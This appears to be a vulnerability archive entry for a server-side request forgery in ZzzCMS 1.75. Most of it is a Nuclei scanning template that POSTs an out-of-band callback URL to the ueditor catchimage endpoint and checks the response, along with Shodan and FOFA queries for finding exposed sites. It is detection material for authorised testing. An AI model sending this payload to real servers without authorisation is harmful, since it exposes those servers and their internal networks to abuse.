---
title: 'zzzcms-ssrf: ZzzCMS 1.75 - Server-Side Request Forgery'
cve: ''
severity: 高危
type: ''
vendor: zzzcms
product: ZzzCMS
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/zzzcms/zzzcms-ssrf.yaml
biupoc_url: https://poc.biu.life/ti/PaEqO_MBk__dWqPjjjmALKvQbrAMs6b-3Wm-LWMiZhAKeouALdafxeXPdUiqYvqk9ZsIZKGyJ-7V-hHFqSZN7hdaFQxLxC3KXxMKL3wp
references:
- https://s4e.io/tools/zzzcms-server-side-request-forgery
- https://wiki.96.mk/Web%E5%AE%89%E5%85%A8/Zzzcms/Zzzcms%201.75%20ssrf/
- https://disk.scan.cm/All_wiki/Qingy%E5%AE%89%E5%85%A8%E6%BC%8F%E6%B4%9E%E5%BA%9320210715/Web%E5%AE%89%E5%85%A8/Zzzcms/Zzzcms%201.75%20ssrf/Zzzcms%201.75%20ssrf.md
- https://ares-x.com/wiki/
---

# zzzcms-ssrf: ZzzCMS 1.75 - Server-Side Request Forgery

> 数据来源：[BiuPoC](https://poc.biu.life/ti/PaEqO_MBk__dWqPjjjmALKvQbrAMs6b-3Wm-LWMiZhAKeouALdafxeXPdUiqYvqk9ZsIZKGyJ-7V-hHFqSZN7hdaFQxLxC3KXxMKL3wp) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：ZzzCMS
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

ZzzCMS (A Lightweight ASP.NET content management system) is vulnerable to SSRF(Server-Side Request Forgery).

## PoC

```yaml
id: zzzcms-ssrf

info:
  name: ZzzCMS 1.75 - Server-Side Request Forgery
  author: ritikchaddha
  severity: high
  description: ZzzCMS (A Lightweight ASP.NET content management system) is vulnerable to SSRF(Server-Side Request Forgery).
  reference:
    - https://www.hacking8.com/bug-web/Zzzcms/Zzzcms-1.75-ssrf.html
  classification:
    cpe: cpe:2.3:a:zzzcms:zzzcms:*:*:*:*:*:*:*:*
    cwe-id: CWE-918
  metadata:
    verified: true
    max-request: 1
    shodan-query: html:"ZzzCMS"
    fofa-query: title="ZzzCMS"
    product: zzzcms
    vendor: zzzcms
  tags: zzzcms,ssrf,oast,vuln

variables:
  filename: "{{to_lower(rand_text_alpha(4))}}"

http:
  - raw:
      - |
        POST /plugins/ueditor/php/controller.php?action=catchimage&upfolder=1 HTTP/1.1
        Host: {{Hostname}}
        Content-Type: application/x-www-form-urlencoded

        source[0]=http://{{interactsh-url}}/{{filename}}.txt

    matchers-condition: and
    matchers:
      - type: word
        part: interactsh_protocol
        words:
          - "http"

      - type: word
        part: body
        words:
          - '{"state":'
          - 'list":'
        condition: and

      - type: status
        status:
          - 200
# digest: 490a0046304402207c3f4e69412871bc2c16b580fdd99bcd92165f8ddd6fbc3ad6c85c4571fac04e02200e9c2913b6bd7d45e74f0f64a0cb222067007391a856df0799e08497b61f991f:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_zzzcms-ssrf-zzzcms-1-75-server-side-request-forgery.yaml`](../../pocs/2025/2025_zzzcms-ssrf-zzzcms-1-75-server-side-request-forgery.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/zzzcms/zzzcms-ssrf.yaml
- https://s4e.io/tools/zzzcms-server-side-request-forgery
- https://wiki.96.mk/Web%E5%AE%89%E5%85%A8/Zzzcms/Zzzcms%201.75%20ssrf/
- https://disk.scan.cm/All_wiki/Qingy%E5%AE%89%E5%85%A8%E6%BC%8F%E6%B4%9E%E5%BA%9320210715/Web%E5%AE%89%E5%85%A8/Zzzcms/Zzzcms%201.75%20ssrf/Zzzcms%201.75%20ssrf.md
- https://ares-x.com/wiki/
